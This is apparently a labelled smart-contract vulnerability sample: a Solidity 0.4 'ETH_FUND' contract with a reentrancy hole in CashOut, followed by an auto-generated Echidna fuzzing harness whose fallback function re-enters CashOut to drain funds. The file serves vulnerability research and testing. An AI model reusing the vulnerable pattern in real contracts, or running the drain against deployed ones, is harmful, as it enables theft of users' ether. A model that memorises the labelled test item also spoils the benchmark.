/*
 * @source: etherscan.io 
 * @author: -
 * @vulnerable_at_lines: 44
 */

pragma solidity ^0.4.19;

contract ETH_FUND
{
    mapping (address => uint) public balances;
    
    uint public MinDeposit = 1 ether;
    
    Log TransferLog;
    
    uint lastBlock;
    
    function ETH_FUND(address _log)
    public 
    {
        TransferLog = Log(_log);
    }
    
    function Deposit()
    public
    payable
    {
        if(msg.value > MinDeposit)
        {
            balances[msg.sender]+=msg.value;
            TransferLog.AddMessage(msg.sender,msg.value,"Deposit");
            lastBlock = block.number;
        }
    }
    
    function CashOut(uint _am)
    public
    payable
    {
        if(_am<=balances[msg.sender]&&block.number>lastBlock)
        {
            // <yes> <report> REENTRANCY
            if(msg.sender.call.value(_am)())
            {
                balances[msg.sender]-=_am;
                TransferLog.AddMessage(msg.sender,_am,"CashOut");
            }
        }
    }
    
    function() public payable{}    
    
}

contract Log 
{
   
    struct Message
    {
        address Sender;
        string  Data;
        uint Val;
        uint  Time;
    }
    
    Message[] public History;
    
    Message LastMsg;
    
    function AddMessage(address _adr,uint _val,string _data)
    public
    {
        LastMsg.Sender = _adr;
        LastMsg.Time = now;
        LastMsg.Val = _val;
        LastMsg.Data = _data;
        History.push(LastMsg);
    }
}

// ===== AUTO-GENERATED ECHIDNA HARNESS (LLM) =====
pragma solidity ^0.4.19;

contract EchidnaHarness {
    ETH_FUND public fund;
    uint256 public deposited;
    uint256 public withdrawn;

    function EchidnaHarness() public payable {
        Log log = new Log();
        fund = new ETH_FUND(address(log));
        fund.Deposit.value(2 ether)(); // attacker deposits 2 ETH
        deposited = 2 ether;
    }

    function attack() public {
        fund.CashOut(1 ether);
        // an honest depositor can never withdraw more than it deposited
        assert(withdrawn <= deposited); // assertion fails => reentrancy CONFIRMED
    }

    function() public payable {
        withdrawn += msg.value;
        if (address(fund).balance >= 1 ether) {
            fund.CashOut(1 ether); // re-enter before balance is decremented
        }
    }
}
